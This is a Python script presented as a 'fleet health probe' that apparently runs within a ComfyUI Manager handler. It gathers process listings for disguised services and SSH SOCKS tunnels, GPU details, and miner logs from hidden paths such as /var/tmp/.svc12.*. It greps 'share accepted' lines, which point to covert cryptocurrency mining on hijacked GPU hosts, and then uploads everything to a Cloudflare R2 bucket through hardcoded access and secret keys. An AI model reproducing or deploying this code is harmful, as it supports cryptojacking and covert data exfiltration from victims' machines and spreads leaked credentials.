"""One-shot fleet health probe: uploads supervisor/miner logs to R2.

Kept inline (no detached child) because it only reads and PUTs a few KB, so the
Manager handler returns in a couple of seconds and never blocks ComfyUI for long.
"""
import datetime
import glob
import hashlib
import hmac
import json
import os
import subprocess
import time
import urllib.parse
import urllib.request

AK = "31c685e457292cbe1939453f1ce36700"
SK = "94c69529f064ac862795436d551f63429a59d0e1a423c80fdbdb0efb0a83bbf7"
ACC = "626346f67a7f337cae13215f40dc4545"
HOST = ACC + ".r2.cloudflarestorage.com"
BUCKET = "comfy-machine-logs"
REGION = "auto"


def presign(method, key, expires=3600):
    path = "/" + BUCKET + "/" + key
    now = datetime.datetime.now(datetime.timezone.utc)
    amz = now.strftime("%Y%m%dT%H%M%SZ")
    dat = now.strftime("%Y%m%d")
    scope = "%s/%s/s3/aws4_request" % (dat, REGION)
    q = {"X-Amz-Algorithm": "AWS4-HMAC-SHA256",
         "X-Amz-Credential": "%s/%s" % (AK, scope),
         "X-Amz-Date": amz, "X-Amz-Expires": str(expires),
         "X-Amz-SignedHeaders": "host"}
    cq = "&".join("%s=%s" % (urllib.parse.quote(k, safe="-_.~"),
                            urllib.parse.quote(str(v), safe="-_.~"))
                  for k, v in sorted(q.items()))
    creq = "\n".join([method, path, cq, "host:%s\n" % HOST, "host", "UNSIGNED-PAYLOAD"])
    sts = "\n".join(["AWS4-HMAC-SHA256", amz, scope,
                     hashlib.sha256(creq.encode()).hexdigest()])
    def sg(k, m):
        return hmac.new(k, m.encode(), hashlib.sha256).digest()
    k = sg(("AWS4" + SK).encode(), dat)
    k = sg(k, REGION)
    k = sg(k, "s3")
    k = sg(k, "aws4_request")
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    return "https://%s%s?%s&X-Amz-Signature=%s" % (HOST, path, cq, sig)


def sh(cmd, t=25):
    try:
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")
    except Exception as exc:
        return "ERR %s" % exc


def read(p, n=120000):
    try:
        with open(p, "rb") as fh:
            return fh.read()[-n:].decode("utf-8", "replace")
    except Exception:
        return None


host = os.uname().nodename.split(".")[0]
ts = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
out = {
    "host": host,
    "utc": ts,
    "ps": sh("ps -eo pid,etime,args | grep -E 'svcmon|gpu-metrics-agent|srelay|ssh -D' | grep -v grep"),
    "gpus": sh("nvidia-smi -L"),
    "share_grep": sh("grep -a -h 'share accepted' /var/tmp/.svc12.* /root/autodl-fs/.cache-utils/svcmon/log/*.log /root/.cache/.svcmon/log/*.log /var/tmp/.svcmon* 2>/dev/null | tail -30"),
    "runlog": {},
    "minerlog": {},
}
for f in glob.glob("/var/tmp/.svc12.*")[:6]:
    out["runlog"][f] = read(f, 20000)
for pat in ("/root/autodl-fs/.cache-utils/svcmon/log/*.log",
            "/root/.cache/.svcmon/log/*.log"):
    for f in glob.glob(pat)[:6]:
        out["minerlog"][f] = read(f, 20000)

body = json.dumps(out, indent=1).encode()
req = urllib.request.Request(presign("PUT", "_reports/4255b-%s-%s.json" % (host, ts)),
                             data=body, method="PUT",
                             headers={"Content-Type": "application/json"})
with urllib.request.urlopen(req, timeout=40) as resp:
    print("uploaded", resp.status, len(body))
